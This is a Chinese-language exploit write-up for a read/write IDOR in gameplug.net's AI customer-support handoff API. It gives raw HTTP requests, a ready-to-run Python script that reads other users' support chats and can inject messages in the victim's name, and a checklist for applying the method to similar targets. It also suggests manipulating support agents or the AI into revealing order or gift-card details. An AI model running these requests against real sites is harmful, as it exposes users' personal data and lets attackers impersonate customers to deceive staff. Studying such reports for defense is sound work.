# gameplug.net 客服 human 通道 (source_id, conversation_id) 归属校验缺失 —— 读写双 IDOR

## 0. 适用面与前置

- 目标：Django REST Framework 站，客服面由 `POST /api/chat/openclaw/`（AI 对话，触发 handoff）
  与 `GET|POST /api/chat/openclaw/human/`（live-agent 阶段读写）组成。
- 前置：一枚任意普通 store realm 用户的 `Authorization: Bearer <access JWT>`
  （自注册即可，`is_staff/is_superuser=false` 不影响利用）。
- 需要的句柄：`source_id`（UUIDv4）+ `conversation_id`（整数）。这对值由
  `POST /api/chat/openclaw/` 的 `handoff` 字段下发，也会出现在坐席/前端回调、
  客服会话链接、用户端"联系客服"跳转参数里。
- 无需管理员权限、无需受害者在线、无需 Origin/Referer（带上更稳）。

## 1. 端点自描述（先确认契约，别猜字段名）

```
OPTIONS /api/chat/openclaw/human/ HTTP/1.1
Host: gameplug.net
```
→ 200 | 302B
```json
{"name":"Openclaw Human",
 "description":"Live-agent phase. POST {source_id, conversation_id, content} to send;\nGET ?source_id=&conversation_id= to poll the conversation.",
 "renders":["application/json","text/html"],
 "parses":["application/json","application/x-www-form-urlencoded","multipart/form-data"]}
```
自描述里**只有两个键，没有任何归属/权限语句** —— 这就是缺陷的语义依据：
handler 的定位键是 `(source_id, conversation_id)` 这一对，而不是"当前用户 + 会话"。

## 2. 建立自己的句柄（阳性对照素材）

```
POST /api/chat/openclaw/ HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
Content-Type: application/json

{"messages":[{"role":"user","content":"Please connect me to a human agent about my order."}]}
```
→ 200 | 567B
```json
{"reply":"Of course — let me connect you with a human agent now.",
 "tool_calls":[],
 "handoff":{"reason":"customer_requested",
            "summary":"Customer asked for a human. Last message: Please connect me to a human agent about my order.",
            "email":"<SELF_EMAIL>",
            "order_number":"",
            "source_id":"<SELF_SRC_UUID>",
            "conversation_id":54,
            "support_hours":{"on_duty":true,"hours":"08:00–18:00","timezone":"Europe/Paris","local_time":"14:16","next_shift":"Tuesday 08:00","owner":"<AGENT_NAME>"}},
 "source":"bot"}
```
要点：`conversation_id` 是小的连续自增整数（实测 51→52→53→54），
`source_id` 是 UUIDv4。缺 `source_id` 时服务端报
`400 | 51B {"error":"source_id and conversation_id required"}` —— 说明整数本身不是唯一键，
**纯整数枚举不成立**，门槛是"拿到或猜到受害者的 source_id"。

## 3. 读侧（IDOR-Read）

```
GET /api/chat/openclaw/human/?source_id=<SELF_SRC_UUID>&conversation_id=54 HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
```
→ 200 | 1054B（只含自己 5 条消息：handoff 摘要、`👤 <SELF_NAME> <SELF_EMAIL>\nAccount orders on file: 0`、AI 转写……）

把这一对换成**他人**的（本例为另一自有账号 306 的 `source_id=3ccc9fd3-...`、`conversation_id=53`），
JWT 仍用 310 的：

→ 200 | 2631B
```json
{"messages":[
  {"id":866,"from":"customer","content":"🤖 Gameplug Support handoff — account modification request\nUser <VICTIM_NAME> requests adding 10 EUR to wallet and 500 loyalty points ..."},
  {"id":867,"from":"customer","content":"👤 <VICTIM_NAME> <VICTIM_EMAIL>\nAccount orders on file: 3\nRecent orders:\n  • GP-<ORDER1> — cancelled/unpaid — 2026-11-10\n  • GP-<ORDER2> — cancelled/unpaid — 2026-11-10\n  • GP-<ORDER3> — cancelled/unpaid — 2026-11-10"},
  {"id":875,"from":"agent","content":"Hi, I'm Gameplug's AI assistant ..."}
 ],
 "agent_last_seen_at":0,"contact_last_seen_at":0,
 "status":"open","agent_name":"<AGENT_NAME>",
 "agent_thumbnail":"/api/chat/openclaw/media/?p=...&s=<SIGNED>"}
```
判据：换句柄不换 JWT，仍 200 且返回**他人 PII + 订单号 + 坐席往来 + 坐席签名媒体 URL** → 读侧成立。

## 4. 写侧（IDOR-Write，冒名注入）

```
POST /api/chat/openclaw/human/ HTTP/1.1
Host: gameplug.net
Authorization: Bearer <SELF_JWT>
Content-Type: application/json

{"source_id":"<VICTIM_SRC_UUID>","conversation_id":53,"content":"probe"}
```
→ 200 | 12B `{"ok": true}`

随即重放第 3 步的 GET → 200 | 2738B，`messages` 末尾新增：
```json
{"id":882,"from":"customer","content":"probe","created_at":1794316681}
```
判据：`from:"customer"` —— 服务端把这条消息归属给**受害者**，
坐席界面会将其当作真实用户发言，可用来误导/诱导坐席执行账号修改等操作。

## 5. 对照与定界（三条必做，否则定性会被推翻）

| 对照 | 请求 | 期望 | 结论 |
|---|---|---|---|
| 身份对照 | `GET /api/auth/profile/`（同一 JWT） | 200，`is_staff:false` | 排除"管理员特权才能读" |
| 匿名对照 | 同一 human URL，**不带** Authorization | `401 \| 58B {"detail":"Authentication credentials were not provided."}` | 不是公开接口，属已认证用户跨用户越权 |
| 键语义 | `GET ?conversation_id=53`（无 source_id） | `400 \| 51B {"error":"source_id and conversation_id required"}` | 整数非唯一键 |
| 配对不匹配 | 自己的 src + 别人的 conv / 随机 UUID + 自己的 conv | `200 \| 16B {"messages": []}` | 只按对查表，从不比对 owner（**不返回 403/404**） |

配对不匹配时静默返回空数组是最容易踩的坑：既容易把阴性误判成"接口不可用"，
也说明服务端根本没有"这不是你的会话"这条分支。

## 6. 影响面（如实）

- 成立：跨用户读取客服会话全文（受害者邮箱、GP- 订单号及状态、AI/坐席完整往来、坐席签名媒体 URL）；
  跨用户写入（以受害者身份注入消息，影响坐席判断与后续操作）。
- 未成立（本轮）：未取得 `gift_card/code/serial/redeem_url`；会话里只有 `GP-` 单号、
  没有对应订单 UUID，因此无法触发 order-details 二次读（该端点需 `uuid + order_number` 双配对，
  单有单号不可读）。要打通"读单号 → 读订单 → 取卡码"还需要额外一步：
  在会话里诱导坐席/AI 回显订单详情或直接把 redeem 链接投给受害者。
- `conversation_id` 自增可预测，但 `source_id` UUID 不可枚举，所以**不是批量扫站漏洞**，
  属"句柄泄露即全量读取"型越权（句柄常见泄露面：客服回调、分享链接、前端状态、
  浏览器历史、Referer、工单截图）。

## 7. 复现脚本

```python
#!/usr/bin/env python3
# gameplug_openclaw_human_idor.py —— 只读验证 + 可选写侧冒名注入
# 用法：python3 gameplug_openclaw_human_idor.py --base https://gameplug.net --token <JWT> \
#         [--victim-src <UUID> --victim-conv <int>] [--write]
import argparse, json, ssl, sys, time, urllib.error, urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def call(base, token, method, path, body=None, timeout=40):
    h = {"User-Agent": UA,
         "Accept": "application/json, text/plain, */*",
         "Origin": base, "Referer": base + "/"}
    if token:
        h["Authorization"] = "Bearer " + token
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(base + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
            raw, code = r.read(), r.status
    except urllib.error.HTTPError as e:
        raw, code = e.read(), e.code
    txt = raw.decode("utf-8", "replace")
    print(f"=== {method} {path} -> {code} | {len(raw)}B")
    print(txt[:2000], "\n")
    return code, txt


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://gameplug.net")
    ap.add_argument("--token", required=True, help="普通 store realm 用户的 access JWT")
    ap.add_argument("--victim-src", help="他人 source_id（UUIDv4）")
    ap.add_argument("--victim-conv", type=int, help="他人 conversation_id（整数）")
    ap.add_argument("--write", action="store_true", help="执行写侧冒名注入（默认只读）")
    ap.add_argument("--sleep", type=float, default=4.3, help="请求间隔，防 CF 限速")
    a = ap.parse_args()

    # 0) 身份对照
    call(a.base, a.token, "GET", "/api/auth/profile/")
    time.sleep(a.sleep)

    # 1) 端点自描述
    call(a.base, a.token, "OPTIONS", "/api/chat/openclaw/human/")
    time.sleep(a.sleep)

    # 2) 建立自己的句柄
    code, txt = call(a.base, a.token, "POST", "/api/chat/openclaw/",
                     {"messages": [{"role": "user",
                                    "content": "Please connect me to a human agent about my order."}]})
    my_src = my_conv = None
    try:
        h = json.loads(txt).get("handoff") or {}
        my_src, my_conv = h.get("source_id"), h.get("conversation_id")
    except Exception:
        pass
    print(f"[own handle] source_id={my_src} conversation_id={my_conv}")
    if not my_src:
        sys.exit("未能取得 handoff 句柄，检查账号/JWT 或 handoff 是否已开启")
    time.sleep(a.sleep)

    # 3) 阳性对照：读自己的会话
    call(a.base, a.token, "GET",
         f"/api/chat/openclaw/human/?source_id={my_src}&conversation_id={my_conv}")
    time.sleep(a.sleep)

    if not (a.victim_src and a.victim_conv):
        print("[!] 未提供 --victim-src/--victim-conv，跳过跨用户读写")
        return

    # 4) 键语义对照：只带 conversation_id
    call(a.base, a.token, "GET",
         f"/api/chat/openclaw/human/?conversation_id={a.victim_conv}")
    time.sleep(a.sleep)

    # 5) 读侧 IDOR
    code, txt = call(a.base, a.token, "GET",
                     f"/api/chat/openclaw/human/?source_id={a.victim_src}&conversation_id={a.victim_conv}")
    if code == 200 and json.loads(txt).get("messages"):
        print("[+] 读侧成立：他人会话内容已返回")
    else:
        print("[-] 读侧未成立：确认 source_id/conversation_id 配对是否精确（不配对会静默返回空数组）")
    time.sleep(a.sleep)

    # 6) 匿名对照
    call(a.base, None, "GET",
         f"/api/chat/openclaw/human/?source_id={a.victim_src}&conversation_id={a.victim_conv}")
    time.sleep(a.sleep)

    # 7) 写侧 IDOR（需显式 --write）
    if a.write:
        call(a.base, a.token, "POST", "/api/chat/openclaw/human/",
             {"source_id": a.victim_src, "conversation_id": a.victim_conv, "content": "probe"})
        time.sleep(a.sleep)
        call(a.base, a.token, "GET",
             f"/api/chat/openclaw/human/?source_id={a.victim_src}&conversation_id={a.victim_conv}")
        print("[!] 复核末尾是否新增 from=customer 的 probe 消息；取证后请清理")


if __name__ == "__main__":
    main()
```

## 8. 同类目标（AI 客服 + human handoff）快速迁移判据

1. 先 `OPTIONS` 拿自描述，看读写键里有没有"当前用户"维度；只有 `(session_id, thread_id)` 这类对 → 高危。
2. `POST` 建一条自己的会话拿句柄格式（UUID / 自增 int / 混合）。
3. 三发定生死：自己的句柄对（基线）→ 他人的句柄对（核心）→ 不带凭据（匿名对照）。
4. 配对不匹配若返回 **200 空数组**而不是 403/404，基本可确认服务端查询只按对定位、无 owner 过滤。
5. 自查句柄泄露面：客服回调 URL、`Referer`、分享/邀请链接、前端 localStorage、
   WebSocket 建连参数、错误上报日志 —— 拿到句柄即等于拿到会话全文。